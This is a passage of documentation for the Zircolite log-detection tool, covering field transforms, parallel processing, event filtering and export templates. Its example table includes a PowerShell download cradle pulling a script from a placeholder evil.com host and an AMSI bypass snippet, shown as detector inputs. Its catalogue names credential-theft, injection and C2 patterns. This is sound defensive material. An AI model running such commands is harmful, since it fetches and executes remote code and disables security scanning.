# Advanced use

## Field transforms

A transform runs a small Python function on a field as events are ingested, in a
[RestrictedPython](https://restrictedpython.readthedocs.io/) sandbox. It can decode Base64
or hex, extract IOCs, categorise values or flag attack techniques, and it usually writes to
a **new** field, so the original stays as it was. Rules and SQL can then match the new field
like any other.

Zircolite ships 55 transforms in 11 categories, all off by default except the two Auditd
ones. They are defined in `config/config.yaml`, with most of their code in
`config/transforms/`.

![Catalogue transforms read CommandLine, Image and QueryName and add new fields beside them, such as Image_TyposquatDetect, which a rule then matches](pics/transforms.svg)

### Enabling transforms

From the command line, by category:

```shell
python3 zircolite.py --transform-list                                    # show categories
python3 zircolite.py --events logs/ --transform-category commandline --transform-category process
python3 zircolite.py --events logs/ --all-transforms                     # everything
```

Or in `config/config.yaml`:

```yaml
transforms_enabled: true

enabled_transforms:
  - proctitle                # Auditd
  - cmd
  # - CommandLine_b64decoded
  # - Image_LOLBinMatch
```

`--transform-category` respects each transform's `source_condition`; `--all-transforms`
ignores it, and the two cannot be combined. No shipped transform lists `xml_input` or
`csv_input`, so on XML and CSV input only `--all-transforms` enables them.

### Defining a transform

Each transform is attached to a field and holds inline code (`type: python`) or names a
file (`type: python_file`):

```yaml
transforms:
  Image:
    - info: "Extract executable name from Image path"
      type: python_file
      file: image_exename.py
      alias: true
      alias_name: Image_ExeName
      source_condition: [evtx_input, json_input]
      enabled: true
```

| Key | Purpose |
|-----|---------|
| `info` | Short description |
| `type` | `python` (inline `code:`) or `python_file` (load `file:`) |
| `code` | Inline code, with `type: python` |
| `file` | A `.py` file, relative to `transforms_dir`, with `type: python_file` |
| `alias` | `true` writes to a new field; `false` replaces the value |
| `alias_name` | The new field's name, with `alias: true` |
| `source_condition` | Input types it applies to: `evtx_input`, `json_input`, `json_array_input`, `xml_input`, `csv_input`, `sysmon_linux_input`, `auditd_input`, `evtxtract_input`, `db_input` |
| `enabled` | Whether it runs, when the file has no `enabled_transforms` list. The shipped one has a list, which decides alone |

`transforms_dir` defaults to `transforms/` beside the config file: `config/transforms/` for
the shipped one, `/opt/zircolite/transforms/` for `-c /opt/zircolite/my.yaml`. An absolute
path works too. Transforms run before [splitting](Usage.md#field-splitting).

### Writing transform functions

The function is named `transform` and takes one argument, the field's value. Numbers can
arrive as numbers; use `str(param)` when you expect text.

- **Allowed:** common built-ins (`len`, `int`, `str`, `tuple`, `enumerate`, `min`, `sum`, …),
  the modules `re`, `base64`, `chardet` and `math` (their public functions only), writes
  into a `dict`, `list` or `set`, and augmented assignment (`+=`, …). `--list-builtins`
  below prints the exact set.
- **Missing:** `bytes`, `sorted` and `zip` (RestrictedPython 9 removed them). Decode hex
  with `base64.b16decode(value, casefold=True)`.
- **Blocked:** file and network access, system calls, other imports, and writes to object
  attributes.

![A transform runs inside the RestrictedPython sandbox: a path goes in and the executable name comes out, while file access, imports, network calls and attribute writes are refused](pics/transform-sandbox.svg)

RestrictedPython limits what transform code can do, but it is not a hard security boundary:
only use transforms from sources you trust. Develop against the tester, which uses the same
sandbox:

```shell
python config/transform_tester.py config/transforms/image_exename.py "C:\Windows\cmd.exe"
python config/transform_tester.py my_transform.py --interactive
python config/transform_tester.py --list-builtins
```

Return an empty string when nothing matches (so `!= ''` filters), prefer `alias: true`, keep
it fast (it runs on every event), and scope it with `source_condition`. A transform is not
called for an empty value.

### The catalogue

Transforms that find several things join them with `|`. Many keep only the first 2 to 4
findings (20 for `ScriptBlockText_NetworkIOCs`); the extractors that can produce the most —
`CommandLine_URLs`, `CommandLine_RegistryPaths`, `CommandLine_Extracted_Creds`,
`CommandLine_HexStrings` and the four `*_b64decoded` — keep everything.

#### Auditd (`auditd`)

These two replace the value instead of adding a field.

| Field | Produces |
|-------|----------|
| `proctitle` | Hex-encoded proctitle decoded to ASCII |
| `cmd` | Hex-encoded cmd decoded to ASCII |

#### Base64 (`base64`)

| Alias field | Produces |
|-------------|----------|
| `CommandLine_b64decoded` | Decoded Base64 found in the command line |
| `ScriptBlockText_b64decoded` | Decoded Base64 found in a PowerShell script block |
| `Payload_b64decoded` | Decoded Base64 found in a payload field |
| `ServiceFileName_b64decoded` | Decoded Base64 found in a service file name |

All four write `b64_detected_cannot_decode` when Base64 is present but does not decode; an
empty value means none was found.

#### Command line (`commandline`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `CommandLine_URLs` | HTTP/HTTPS/FTP URLs | the URLs themselves |
| `CommandLine_RegistryPaths` | Registry key paths | the paths themselves |
| `CommandLine_Length` | Length bucket | `SHORT:` `NORMAL:` `LONG:` `VERY_LONG:` `EXTREME:` + the length |
| `CommandLine_EntropyScore` | Shannon entropy | `LOW:` `MEDIUM:` `NORMAL:` `HIGH:` `VERY_HIGH:` + the score |
| `CommandLine_XORIndicators` | XOR operations and keys | `BXOR_OP` `BYTE_XOR` `XOR_LOOP` `XOR_KEY:<key>` |
| `CommandLine_AMSIBypass` | AMSI bypass techniques | `AMSI_REF` `AMSI_INIT_FAILED` `AMSI_CONTEXT` `AMSI_SCAN_BUFFER` `AMSI_REFLECTION` `AMSI_DLL` |
| `CommandLine_HexStrings` | Hex-encoded strings | `0x_HEX` `CONT_HEX` `DECODED:<text>` |
| `CommandLine_EnvVarObfuscation` | Environment-variable abuse | `ENV_CHAR_EXTRACT` `MULTI_ENV_VAR:<n>` `ENV:<VAR>` |
| `CommandLine_DownloadCradle` | Download cradles | `DOWNLOADSTRING` `DOWNLOADFILE` `DOWNLOADDATA` `INVOKE_WEBREQUEST` `INVOKE_RESTMETHOD` `WEBCLIENT` `BITSTRANSFER` `CERTUTIL_DOWNLOAD` `BITSADMIN_DOWNLOAD` `CURL_WGET` |
| `CommandLine_EvasionTechniques` | Hollowing, injection, ETW | `PROCESS_HOLLOWING` `REFLECTIVE_DLL` `TOKEN_MANIPULATION` `MEMORY_ALLOC` `REMOTE_THREAD` `SYSCALL` `ETW_BYPASS` |
| `CommandLine_LateralMovement` | Remote-execution tooling | `LATERAL:` + `PSEXEC` `REMOTE_SERVICE` `WMI` `WINRM` `RDP` `SMB` `SSH` `DCOM` `AT_REMOTE` |
| `CommandLine_DataStaging` | Collection before exfiltration | `STAGING:` + `ARCHIVE` `BULK_COPY` `DB_DUMP` `EMAIL_COLLECT` `FILE_HUNT` `AD_DUMP` |
| `CommandLine_C2Indicators` | C2 framework fingerprints | `C2:` + `COBALT_STRIKE` `METASPLOIT` `SLIVER` `EMPIRE` `HAVOC` `COVENANT` `GENERIC_PIPE` |
| `CommandLine_PersistenceCategory` | Persistence mechanisms | `PERSIST:` + `SCHED_TASK` `SERVICE` `REG_RUN` `WMI_SUB` `STARTUP_FOLDER` `DLL_SEARCH` `CRON` `SYSTEMD` `LAUNCH_AGENT` `BOOT` |
| `CommandLine_ReconIndicators` | Reconnaissance commands | `RECON:` + `SYSINFO` `NETWORK` `USER_ENUM` `DOMAIN` `SHARE` `PROCESS` `SECURITY` |
| `CommandLine_ConcatDeobfuscate` | Concatenation obfuscation | `DEOBF:CARET` `DEOBF:CONCAT:<reconstructed>` `DEOBF:FORMAT_OP` `DEOBF:BACKTICK` `DEOBF:ENV_SUBSTR` |
| `CommandLine_CryptoMining` | Mining pools, wallets, miners | `MINING:PROTOCOL` `MINING:POOL:<name>` `MINING:TOOL:<name>` `MINING:MINER_ARGS` and `MINING:WALLET:` + `MONERO` `BITCOIN` `ETHEREUM` |
| `CommandLine_InjectionTechnique` | Injection technique class | `INJECT:` + `CLASSIC` `ALLOC_WRITE` `HOLLOWING` `APC` `THREAD_HIJACK` `CALLBACK` `MAPPING` `ETW_BYPASS` `SHELLCODE_ALLOC` |

#### Credentials (`credentials`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `CommandLine_Extracted_Creds` | Credentials passed to `net`, `wmic`, `psexec` | the matched credential strings |

#### Process (`process`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `Image_ExeName` | — | the executable name, without the path |
| `Image_LOLBinMatch` | Living-off-the-land binaries | `LOLBIN:<name>` |
| `Image_TyposquatDetect` | Typosquatted process names | `TYPOSQUAT:<target>(<techniques>)`, techniques among `HOMOGLYPH` `CHAR_ADD` `CHAR_OMIT` `CHAR_SWAP` |
| `Image_PathAnomaly` | Execution from odd locations | `TEMP_DIR` `WINDOWS_TEMP` `USER_TEMP` `APPDATA` `DOWNLOADS` `USER_DESKTOP` `USER_MEDIA_DIR` `RECYCLE_BIN` `PUBLIC_PROFILE` `PERFLOGS` |
| `Image_StagingDirectory` | Known staging directories | `STAGING:` + `ProgramData` `WindowsTemp` `RootTemp` `PerfLogs` `PublicProfile` `RecycleBin` `UNC_Path` `LinuxTmp` `DevShm` `VendorFolder` |
| `Image_MasqueradeDetect` | System binaries in the wrong directory | `MASQUERADE:<exe_name>` |
| `ParentImage_ExeName` | — | the parent executable name |
| `ParentImage_SpawnAnomaly` | Suspicious parents | `ANOMALY:` + `OFFICE_SPAWN` `BROWSER_SPAWN` `PDF_SPAWN` `SCRIPT_CHAIN` `WMI_SPAWN` `TASK_SPAWN` `JAVA_SPAWN` |

`Image_TyposquatDetect` compares names against 31 impersonation targets of five characters
or more, and never flags the 156 legitimate executables it whitelists, short names such as
`cmd` and `wmic` among them.

#### PowerShell (`powershell`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `ScriptBlockText_ObfuscationIndicators` | Obfuscation constructs | `CHAR_SUBST` `STR_CONCAT` `JOIN_OP` `FORMAT_STR` `VAR_SUBST` `ENC_CMD` `GZIPSTREAM` `FROMBASE64` `IO_COMPRESSION` `DEFLATESTREAM` `MEMORYSTREAM` |
| `ScriptBlockText_XORPatterns` | XOR keys and loops | `XOR_KEY:<key>` `XOR_LOOP` `BYTE_ARRAY_XOR` `COMMON_XOR_KEY:<key>` |
| `ScriptBlockText_ReflectionAbuse` | .NET reflection abuse | `ASSEMBLY_LOAD` `DYNAMIC_LOAD` `TYPE_REFLECTION` `INVOKE_METHOD` `GET_MEMBER` `DELEGATE_CREATION` |
| `ScriptBlockText_ShellcodeIndicators` | Shellcode execution | `EXEC_MEMORY_ALLOC` `KERNEL32_REF` `NTDLL_REF` `CREATE_THREAD` `NOP_SLED` `MEMORY_COPY` `POINTER_OP` |
| `ScriptBlockText_NetworkIOCs` | Embedded IOCs | `IP:<addr>` `URL:<url>` `DOMAIN:<domain>` |
| `ScriptBlockText_StagerDetect` | Stager patterns | `STAGER:` + `REFLECTION_LOAD` `STAGED_IEX` `INMEMORY_NET` `AMSI_THEN_EXEC` `APPDOMAIN` `RUNSPACE` `CLM_BYPASS` `WIN32_API` |
| `ScriptBlockText_PackerIndicators` | Packers and crypters | `PACKER:` + `GZIP` `DEFLATE` `MULTI_ENCODE` `NESTED_IEX` `CUSTOM_ENCODING` `REVERSAL` `VAR_SUBSTITUTION` `INVOKE_OBFUSCATION` `SECURESTRING` |

#### Network (`network`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `QueryName_TLD` | — | the top-level domain |
| `QueryName_EntropyScore` | DGA candidates | the entropy score as a number (`0` when not applicable) |
| `QueryName_TyposquatDetect` | Typosquatted well-known domains | `TYPOSQUAT_<class>:<target>(<techniques>)` and `SUSPICIOUS_TLD:<tld>`. Classes: `GOV_US` `GOV_UK` `GOV_EU` `GOV_FR` `GOV_DE` `BANK` `CRYPTO` `TECH` `EMAIL` `CLOUD` `SECURITY` `SHIPPING`. Techniques: `HOMOGLYPH` `CHAR_SWAP` `CHAR_MANIP` `AFFIX` `EMBEDDED` `SIMILAR` |
| `QueryName_SubdomainAnalysis` | Tunnelling-shaped subdomains | `DNS:DEEP_SUB:<depth>` `DNS:LONG_SUB:<length>` `DNS:HEX_SUBDOMAIN` `DNS:B64_SUBDOMAIN` `DNS:HIGH_ENTROPY_SUB` `DNS:NUMERIC_SUB`, the first four kept |
| `DestinationIp_ObfuscationCheck` | Hex/octal/decimal IP encoding | `OBFUSCATED_IP:<value>` |
| `DestinationPort_Category` | Port purpose | 58 labels: named services (`HTTP` `HTTPS` `SMB` `RDP` `SSH` `WINRM` `KERBEROS` …) plus `WELL_KNOWN`, `EPHEMERAL` and `HIGH_PORT`. The full map is in `config/transforms/destinationport_category.py` |

#### File (`file`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `TargetFileName_URLDecoded` | — | the URL-decoded path |
| `TargetFileName_DoubleExtension` | Double-extension tricks | `DOUBLE_EXT:<ext1>.<ext2>`, e.g. `DOUBLE_EXT:pdf.exe` |
| `TargetFileName_SensitiveFile` | Access to security-sensitive files | `SENSITIVE:` + `CREDENTIAL_STORE` `NTDS` `SSH_KEY` `CERT_PRIVATE` `BROWSER_DATA` `CONFIG` `MEMORY_DUMP` |

#### User and authentication (`user`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `User_Name` | — | the username, without the domain |
| `User_Domain` | — | the domain part of the user field |
| `LogonType_Description` | — | `SYSTEM` `INTERACTIVE` `NETWORK` `BATCH` `SERVICE` `UNLOCK` `NETWORK_CLEARTEXT` `NEW_CREDENTIALS` `REMOTE_INTERACTIVE` `CACHED_INTERACTIVE` `CACHED_REMOTE_INTERACTIVE` `CACHED_UNLOCK`, or `UNKNOWN:<value>` |

#### Hash (`hash`)

| Alias field | Produces |
|-------------|----------|
| `Hash_MD5` | The MD5 value from Sysmon's `Hashes` field |
| `Hash_SHA256` | The SHA256 value from Sysmon's `Hashes` field |

#### Registry (`registry`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `TargetObject_SuspiciousRegistry` | Persistence keys | `RUN_KEY` `SERVICE_KEY` `IFEO` `APPINIT_DLLS` `WINLOGON` `COM_HIJACK` `SCHED_TASK` `SECURITY_POLICY` |

### Transforms in action

| Input | Result |
|-------|--------|
| `powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://evil.com/mal.ps1')"` | `CommandLine_DownloadCradle` → `DOWNLOADSTRING\|WEBCLIENT`, `CommandLine_URLs` → `http://evil.com/mal.ps1` |
| `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')` | `CommandLine_AMSIBypass` → `AMSI_REF\|AMSI_REFLECTION` |
| `C:\Users\Public\svch0st.exe` | `Image_TyposquatDetect` → `TYPOSQUAT:svchost(HOMOGLYPH)` |
| `micros0ft.xyz` | `QueryName_TyposquatDetect` → `TYPOSQUAT_TECH:microsoft(HOMOGLYPH,CHAR_SWAP)\|SUSPICIOUS_TLD:xyz` |

### Querying transform results

New fields are ordinary columns. Keep the database with `--unified-db --dbfile events.db`
and query it:

```sql
-- Obfuscated commands: long and high-entropy
SELECT * FROM logs
WHERE CommandLine_Length LIKE 'EXTREME%' AND CommandLine_EntropyScore LIKE 'VERY_HIGH%';

-- Which injection techniques appear, and how often
SELECT CommandLine_InjectionTechnique, COUNT(*) AS n FROM logs
WHERE CommandLine_InjectionTechnique != '' GROUP BY 1 ORDER BY n DESC;
```

They also appear in `detected_events.json`, under each detection's `matches`:

```shell
# Every LOLBin seen, deduplicated
jq -r '[.[].matches[].Image_LOLBinMatch // empty] | unique | .[]' detected_events.json
```

## Working with large datasets

### Automatic processing optimization

Events go into SQLite databases, either one per input file (**per-file**) or one for all
of them (**unified**). Per-file runs can process files in parallel and free each database
when its file is done; a unified database lets [correlation rules](Usage.md#sigma-correlation-rules)
span files.

![Per-file: each file gets its own database, processed in parallel. Unified: every file goes into one database, where a correlation can link events from different files](pics/db-layouts.svg)

Given several files, auto mode weighs them against free RAM and CPUs, then picks the layout
and whether to run in parallel. In a container, free RAM is what its cgroup v2 limit leaves
([memory budget](Internals.md#memory-budget)):

```
╭─────────────────────────── Workload ──────────────────────────╮
│ Files     4 (478.2 MB total, avg 119.6 MB)                    │
│ System    33.7 GB RAM available, 10 CPUs                      │
│ Database  per-file                                            │
│           Few large files detected (4 files, avg 119.6 MB)    │
│ Parallel  4 workers                                           │
╰───────────────────────────────────────────────────────────────╯
```

**Layout.** One file is always per-file. For several, the first question answered "yes"
decides:

```mermaid
%%{init: {"flowchart": {"rankSpacing": 22, "nodeSpacing": 40}}}%%
flowchart TD
    A([Several files]) --> C{{"Correlation rules loaded?"}}
    C -->|no| M{{"Under 2 GB free, or estimated<br/>footprint over 85% of free RAM?"}}
    C -->|yes| U1[Unified]
    M -->|no| S{{"10+ files averaging 5 MB or less,<br/>EVTX averaging 1,000 records or less?"}}
    M -->|yes| P1[Per-file]
    S -->|no| L{{"Fewer than 5 files<br/>averaging 50 MB or more?"}}
    S -->|yes| U2[Unified]
    L -->|no| R{{"8 GB+ RAM and 3+ files?"}}
    L -->|yes| P2[Per-file]
    R -->|no| T{{"10+ files?"}}
    R -->|yes| P3[Per-file]
    T -->|no| P4[Per-file]
    T -->|yes| U3[Unified]

    classDef unified fill:#e8f1fb,stroke:#3b82c4,color:#123
    classDef perfile fill:#eef7ee,stroke:#3f9a4b,color:#123
    class U1,U2,U3 unified
    class P1,P2,P3,P4 perfile
```

- **Footprint.** An in-memory database is 3.5 to 5 times the size of its logs. Uncompressed
  EVTX averaging 100 MB or more counts at 2.5 times, and 2 times from 512 MB, because its
  records are bulkier than the rows they become.
- **Small EVTX files.** Windows allocates logs ahead of their records, so record counts come
  from the chunk headers, not the size. Small files averaging more than 1,000 records go
  per-file, to spread over workers: on 1,692 files holding 4.6 million records, that took
  53 s against 214 s unified.
- **Correlations** force the unified layout with several files, ignoring `--executor process`
  and `--parallel-workers`; only `--no-auto-mode` keeps per-file, with a warning.

**Parallelism** applies to per-file runs only:

```mermaid
flowchart LR
    A([Per-file run of several files,<br/>or of one EVTX file in slices]) --> B{{"Under 1 GB free?"}}
    B -->|no| W{{"2+ workers affordable?"}}
    W -->|yes| L{{"Largest file's or slice's estimate<br/>over 60% of usable RAM?"}}
    L -->|no| Y[Parallel]
    B -->|yes| N[One file at a time]
    W -->|no| N
    L -->|yes| N

    classDef yes fill:#eef7ee,stroke:#3f9a4b,color:#123
    classDef no fill:#fbeaea,stroke:#c0443c,color:#321
    class Y yes
    class N no
```

In a parallel run, a large EVTX file is cut into slices of about 65,536 records or 128 MiB,
whichever a slice reaches first, each a working database, so one big file no longer keeps a
single worker busy after the others finish. The detections still list each rule once per
file. This happens when the ruleset and outputs allow it
([slices](Internals.md#slices-of-large-evtx-files)). The checks above read what the workers
are handed, slices included: with 3 GB free, a 2 GB log is too big for a worker whole, and
its slices are not.

**One large file** is read the same way: a single EVTX file holding two slices or more goes
to worker processes rather than through one core. Its row IDs are then unique and increasing
rather than consecutive, as for any sliced file, and its memory follows the worker count
([Memory usage](#memory-usage)). `--no-parallel` reads it whole, in one database.

**The slice size** follows the input and the machine. `--slice-size auto`, the default,
cuts at 128 MiB and halves that, down to 16 MiB, in two cases:

- the EVTX input holds less than one slice per CPU core: a Sysmon log of 150 MiB read on
  ten cores is cut into ten slices rather than three, and takes about a third less time
  for about twice the CPU time and memory;
- the machine has under about 1 GiB of RAM per core: smaller slices let more workers start
  in the memory there is.

Give a number of MiB to set the size yourself:

```shell
python3 zircolite.py --events Security.evtx --slice-size 128   # the size of large inputs, on any machine
python3 zircolite.py --events logs/ --slice-size 64            # smaller databases, less memory per worker
```

Where the cut falls can change a row ID, and the type of a column that holds numbers in
some events and text in others. To repeat a run exactly on another machine, pass the size
it printed (`cut into 10 slices of up to 16 MiB`) or recorded in `--performance-json`
(`settings.slice_size_mib`). `--no-auto-mode` cuts at 128 MiB unless `--slice-size` names
another size, and `--parallel-workers` never moves the cut.

**Overriding it:**

```shell
python3 zircolite.py --events logs/ --no-auto-mode            # per-file, threads
python3 zircolite.py --events logs/ --unified-db              # one database
python3 zircolite.py --events logs/ --no-parallel             # one file at a time
python3 zircolite.py --events logs/ --parallel-workers 8
python3 zircolite.py --events logs/ --parallel-memory-limit 80
```

`--parallel-workers` above 1 enables parallelism even where auto mode would not, as long as
the run stays per-file; when auto mode picks unified, add `--no-auto-mode`.

### Parallel processing

`--executor auto` runs files in separate processes when there are at least two, or one EVTX
file in two slices or more, they hold 32 MiB or more in total, and CPU and RAM allow two
process workers or more; otherwise it uses threads, as does `--no-auto-mode`. Processes are
much faster on large inputs, because
ingestion and rule matching are Python-heavy, but each one loads the ruleset and costs an
interpreter's memory (128 MB plus its file's estimate). `--executor process` keeps a run of
several files per-file and parallel even where auto mode would unify it. `--no-parallel`,
`--unified-db`, `--strict` and `--profile-rules` take precedence. Results are the same
whichever executor runs them.

The parallel path also:

- **starts the largest files first**, so small ones fill the gaps at the end;
- **waits when memory is tight**: above `--parallel-memory-limit` (85% by default), new files
  wait until running ones finish;
- **recalibrates** its memory estimate after the first file;
- **writes results as each file completes**, except with `--csv`, whose header must cover
  every file.

### Memory usage

Per-file runs free each database after its file; parallel runs hold one per worker, beside
about 130 MiB of interpreter and ruleset each. To use less memory, keep working databases on
disk (`--working-db disk`), run fewer workers (`--parallel-workers`), cut EVTX files into
smaller slices (`--slice-size 64`), and skip irrelevant files and events with the filters
below. Memory is sampled, so the peak shown in
[Summary](Usage.md#terminal) can miss a short spike.

**Forwarded events.** On logs collected by Windows Event Forwarding with rendered text,
about half of every working database is the `Message` each event carries, a rendering of
fields the event already has. Few rules read `Message`: two of the default ruleset, both
for MSSQL events of the Application channel, and at most five of any other shipped Windows
ruleset. Where neither the rendered text nor those rules matter, add `RenderingInfo` to
`exclusions` in the [field configuration](Usage.md#field-mappings-exclusions-and-aliases).
The whole rendered block is then dropped at ingestion, `Message` and the rendered level,
task, opcode and keyword names, from detections, timelines and packages as well.

## Filtering

### Early event filtering

Zircolite drops events that no rule can match **before** flattening and inserting them,
based on their **Channel** and **EventID**.

![The ruleset's channel and EventID pairs act as a sieve: matching events reach SQLite, the rest are dropped before insertion](pics/event-filter.svg)

When rules load, each channel the ruleset names gets the set of EventIDs its rules can
match. An event is dropped when no rule claims its channel, or when its EventID is outside
that channel's set. An event with no usable Channel, or no usable EventID on a channel some
rule claims, is **kept**. Zircolite reports the filter at load time and shows the counts in **Summary**:

```
Event filter enabled: 36 channels, 34 EventID-bounded (214 channel/eventID pairs)
any EventID allowed on: Security, Windows PowerShell

Log source   412,003 events filtered out (75.0% of events passed the filters)
```

The second line names the channels where some rule accepts any EventID, so nothing is
dropped there. The percentage is the share of events read that passed the event and time filters.

The filter is off:

- with `--no-event-filter`, `event_filter.enabled: false`, `--package` or an all-events
  timeline (the default scope of `--timeline`);
- for Sysmon for Linux and Auditd, which carry no Channel or EventID, unless
  `event_filter.filter_all_sources` is set;
- while a correlation rule is loaded, since absence conditions and observation windows need
  every event;
- when a mapping, alias or active transform can rewrite Channel or EventID (the log says
  which), because the filter reads the raw values before they run;
- when the ruleset yields no usable Channel or EventID bound.

The filter reads Channel and EventID from the raw event through configurable paths, so
pre-flattened and ECS logs work as well as EVTX. `config/config.yaml` ships seven channel
paths and ten EventID paths:

```yaml
event_filter:
  enabled: true
  channel_fields:
    - Event.System.Channel      # EVTX
    - Channel                   # Pre-flattened
    - winlog.channel            # Elastic Winlogbeat
    # … System.Channel, channel, log_name, LogName
  eventid_fields:
    - Event.System.EventID
    - EventID
    - winlog.event_id
    # … seven more
  filter_all_sources: false     # true: filter Sysmon for Linux and Auditd too
```

How the bounds are read from rule SQL is in
[Internals → Event filter bounds](Internals.md#event-filter-bounds).

### File filters

Skip files before they are opened:

```shell
python3 zircolite.py --events logs/ --select sysmon                      # names containing "sysmon"
python3 zircolite.py --events logs/ --select operational --avoid defender
python3 zircolite.py --events logs/ --file-pattern "Security*.evtx"      # a glob
python3 zircolite.py --events logs/ --no-recursion                       # top directory only
```

> [!IMPORTANT]
> `--select` and `--avoid` match the **file name only**, never the directory:
> `--select HOST01` does not select `logs/HOST01/Security.evtx`. Use `--file-pattern`, or
> point `--events` at the directory you want.

### Time filters

`--after` (`-A`) and `--before` (`-B`) keep events within a time range. Both bounds are
inclusive and can be used alone.

```shell
python3 zircolite.py --events logs/ -A 2021-06-02T22:40:00 -B 2021-06-02T23:00:00
```

The value is `YYYY-MM-DDTHH:MM:SS`. The filter reads the `--timefield` column (or the
detected one), and understands epoch seconds or milliseconds, a trailing `Z`, UTC offsets
and a space instead of `T`.

### Rule selection

These options choose which loaded rules run. Each one tests a rule on its own, and a rule
runs only if it passes them all.

| Option | A rule runs when |
|--------|------------------|
| `-R`, `--rulefilter` | its title contains none of the texts (case-sensitive) |
| `--min-level` | its level is this one or above; no level counts as `informational` |
| `--rule-status` | its status is one of those listed; no status counts as `experimental` |
| `--include-tag` | one of its tags is a listed tag or sits below one at a dot: `attack.t1059` selects `attack.t1059.001`, not `attack.t10590` |
| `--exclude-tag` | none of its tags is, or sits below, a listed tag. Exclusion wins over inclusion |

Tags and statuses ignore case. A rule without tags never passes `--include-tag`. The YAML
keys are `rules.filters`, `min_level`, `status`, `include_tags` and `exclude_tags`.

```shell
python3 zircolite.py --events logs/ --rule-status stable test \
    --exclude-tag detection.threat-hunting --min-level high
```

- Selection runs as the rules load. Rules with identical SQL run once, under the title of
  the highest-level one, and selection applies before that merge: leaving one rule out
  leaves the others with the same SQL running under their own titles. A rule left out does
  not widen the [event filter](#early-event-filtering).
- A correlation is selected on its own status, tags and level. Its plan carries the
  conditions of the rules it refers to, so leaving those out does not change its alerts.
- An all-events timeline can still list the source records when selection removes every
  loaded rule. Other runs stop with exit code 1 and name the options used. A
  tag that no loaded rule carries is reported, and an empty tag or `-R` filter is refused.
- `--save-ruleset` writes every converted rule; status and tags stay in the file, so the
  selection applies again when it is loaded. `--test-rules` runs only the selected rules.
- [`--profile-rules`](Usage.md#rule-performance-profiling) shows which rules are slow on
  your data.
- `--limit N` drops the output of any rule matching more than N events (alerts, for a
  correlation), counted per database: per file in per-file runs, corpus-wide in unified
  ones. It does not save the work of running the rule.

## Templating and formatting

Jinja2 templates reshape detections for other tools:

```shell
python3 zircolite.py --events sample.evtx \
    --template templates/exportForSplunk.tmpl --templateOutput exportForSplunk.json
python3 zircolite.py --events sample.evtx --timesketch
python3 zircolite.py --events sample.evtx --navigator-output
```

Pair one `--templateOutput` with each `--template` to write several at once. The shortcuts
write `timesketch-<RAND>.jsonl` and `navigator-<RAND>.json` (or the name given to
`--navigator-output`), so repeated exports never overwrite each other. Like `-c` and `-r`, they prefer a template of that name
in the working directory's `templates/`.

### Importing a Zircolite timeline into Timesketch

This command produces the full investigative timeline and a detection feed for Timesketch.

```shell
python3 zircolite.py -e logs/ --timeline case.csv \
    -t templates/exportForTimesketch.tmpl -T detections.jsonl
```

| File | What it contains | How to import it |
|------|------------------|------------------|
| `case.csv` | Every ingested record, including unmatched events, plus correlation alerts. One event that matches two rules has one row with `MatchCount` set to 2. | In Timesketch's header mapping, choose `Timestamp` for `datetime`, `EventTitle` for `message`, and the constant `Event time` for `timestamp_desc`. The standard profile also includes `Details`, `EventRef` and `EvidenceRefs`. |
| `detections.jsonl` | One row per reported rule match or correlation alert. Two rules matching an event produce two rows. | The shipped template supplies `message` from the rule title, `datetime` from the configured `--timefield`, and `timestamp_desc` as `Event time`. |

Timesketch requires an ISO 8601 event time. The native timeline retains unparseable
timestamps at the end and reports their count. Review those rows before import.
The `--timesketch` shortcut writes `timesketch-<RAND>.jsonl`. Use `-t` and `-T` as above
to choose a filename. For the template, select an ISO 8601 field with `--timefield`.
[Timesketch's import guide](https://timesketch.org/guides/user/import-from-json-csv/)

`--timeline-scope` and `--timezone` apply to the native timeline file. Templates receive
rule results and their matches. To compare Windows records across runs, use the original
host, channel, event record ID and time. A template's `row_id`, when present, is local to
the working database and can change when an all-events timeline disables early filtering.

The shipped template preserves a source field that shares a name with Timesketch or rule
metadata under a `source_` prefix. For example, `message` holds the rule title and
`source_message` holds the original log message. If the input already contains
`source_message`, it keeps that name and the original `message` becomes
`source_source_message`. A source `timestamp` is preserved the same way so Timesketch
can derive its microsecond timestamp from the exported `datetime`.

### Available templates

| Template | Output | Use case |
|----------|--------|----------|
| `exportForSplunk.tmpl` | NDJSON | Splunk HEC or bulk import |
| `exportForSplunkWithRuleID.tmpl` | NDJSON | Splunk, with the rule ID |
| `exportForELK.tmpl` | NDJSON | Elasticsearch / ELK |
| `exportForZinc.tmpl` | Bulk JSON | OpenSearch/Elasticsearch bulk API, each record after an `index` action line |
| `exportForTimesketch.tmpl` | NDJSON | Timesketch; shortcut `--timesketch` |
| `exportNDJSON.tmpl` | NDJSON | Generic: rule metadata plus event fields |
| `exportSummaryCSV.tmpl` | CSV | One row per rule, for triage |
| `exportForSARIF.tmpl` | JSON | [SARIF](https://sarifweb.azurewebsites.net/), for CI pipelines |
| `exportForAttackNavigator.tmpl` | JSON | [ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) layer; shortcut `--navigator-output` |

### Append mode

`--template-append` (or `output.template_append: true`) adds to template output instead of
overwriting it:

```shell
python3 zircolite.py --events logs/ \
    --template templates/exportForSplunk.tmpl --templateOutput exportForSplunk.ndjson \
    --template-append
```

> [!WARNING]
> Append only to **line-oriented** output (NDJSON, bulk JSON). `exportForSARIF.tmpl`
> and `exportForAttackNavigator.tmpl` each write one JSON document, which a second run would
> make invalid.

## Timeline Details and value maps

`config/timeline.yaml` decides what the [timeline](Usage.md#timeline)'s `Details` and
`ExtraFields` columns show. To change it, pass a copy with `--timeline-config`.

```yaml
details:
  skip: [OriginalLogfile, Keywords, Opcode]          # never shown
  layouts:
    - when: {Channel: Security, EventID: [4624, 4625]}
      title: Windows logon
      show: [TargetUserName, LogonType, IpAddress, WorkstationName]
value_maps:
  LogonType:
    3: Network
    10: RemoteInteractive
```

- **Layouts.** An event takes the first layout whose `when` fields all hold one of the values
  listed, compared as text and ignoring case. `Details` then lists the layout's `show` fields
  the event carries, in that order, and `ExtraFields` every other field, in name order. An
  event no layout matches lists all its fields in `Details`. The shipped layouts cover Sysmon
  on Windows and Linux, the common Security, System and PowerShell events, Defender
